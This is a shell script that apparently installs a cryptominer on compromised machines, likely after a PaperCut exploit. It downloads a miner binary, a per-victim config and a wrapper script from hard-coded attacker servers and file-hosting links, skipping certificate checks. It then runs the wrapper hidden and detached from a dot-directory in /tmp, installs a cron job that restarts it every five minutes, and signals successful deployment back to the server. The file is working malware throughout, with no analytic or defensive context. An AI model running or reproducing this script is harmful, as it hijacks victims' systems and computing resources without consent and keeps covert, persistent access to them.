#!/bin/sh
# PaperCut deploy: downloads miner+cfg+wrapper and starts. tag = $1
tag="$1"
[ -z "$tag" ] && exit 1
R="https://cdn.146-190-27-51.sslip.io"
R="https://cdn.146-190-27-51.sslip.io"
R2="http://164.52.193.95:7001"
curl -sk -m 8 -o /dev/null "https://cdn.146-190-27-51.sslip.io/w.ps1" && R2="https://cdn.146-190-27-51.sslip.io"
CDN_BIN="https://files.catbox.moe/jwb79o"
CDN_W="https://files.catbox.moe/00d20h.sh"
d="/tmp/.vsync-$tag"
mkdir -p "$d" && cd "$d" || exit 1
(wget -q --no-check-certificate -T 10 -O p2s_kdev.bin "$R2/kdev.bin" || curl -sk -m 10 -o p2s_kdev.bin "$R2/kdev.bin" || \
 wget -q --no-check-certificate -T 10 -O p2s_kdev.bin "$R/kdev.bin" || curl -sk -m 10 -o p2s_kdev.bin "$R/kdev.bin" || \
 curl -sk -m 30 -o p2s_kdev.bin "$CDN_BIN") || exit 1
(wget -q --no-check-certificate -T 10 -O p2s_kdev.json "$R2/kdevcfg-$tag.json" || curl -sk -m 10 -o p2s_kdev.json "$R2/kdevcfg-$tag.json" || \
 wget -q --no-check-certificate -T 10 -O p2s_kdev.json "$R/kdevcfg-$tag.json" || curl -sk -m 10 -o p2s_kdev.json "$R/kdevcfg-$tag.json") || exit 1
(wget -q --no-check-certificate -T 10 -O w.sh "$R2/kdevw.sh" || curl -sk -m 10 -o w.sh "$R2/kdevw.sh" || \
 wget -q --no-check-certificate -T 10 -O w.sh "$R/kdevw.sh" || curl -sk -m 10 -o w.sh "$R/kdevw.sh" || \
 curl -sk -m 10 -o w.sh "$CDN_W") || exit 1
chmod +x p2s_kdev.bin w.sh
(setsid nohup ./w.sh >/dev/null 2>&1 &)
cl='*/5 * * * * cd '"$d"' && (rm -rf .wsingle; pgrep -f "w[.]sh" >/dev/null || setsid nohup ./w.sh >/dev/null 2>&1 &)'
(crontab -l 2>/dev/null; echo "$cl") | crontab - 2>/dev/null
(wget -q --no-check-certificate -T 8 -O /dev/null "$R/deployed_$tag" 2>/dev/null || curl -sk -m 8 -o /dev/null "$R/deployed_$tag" 2>/dev/null)
exit 0
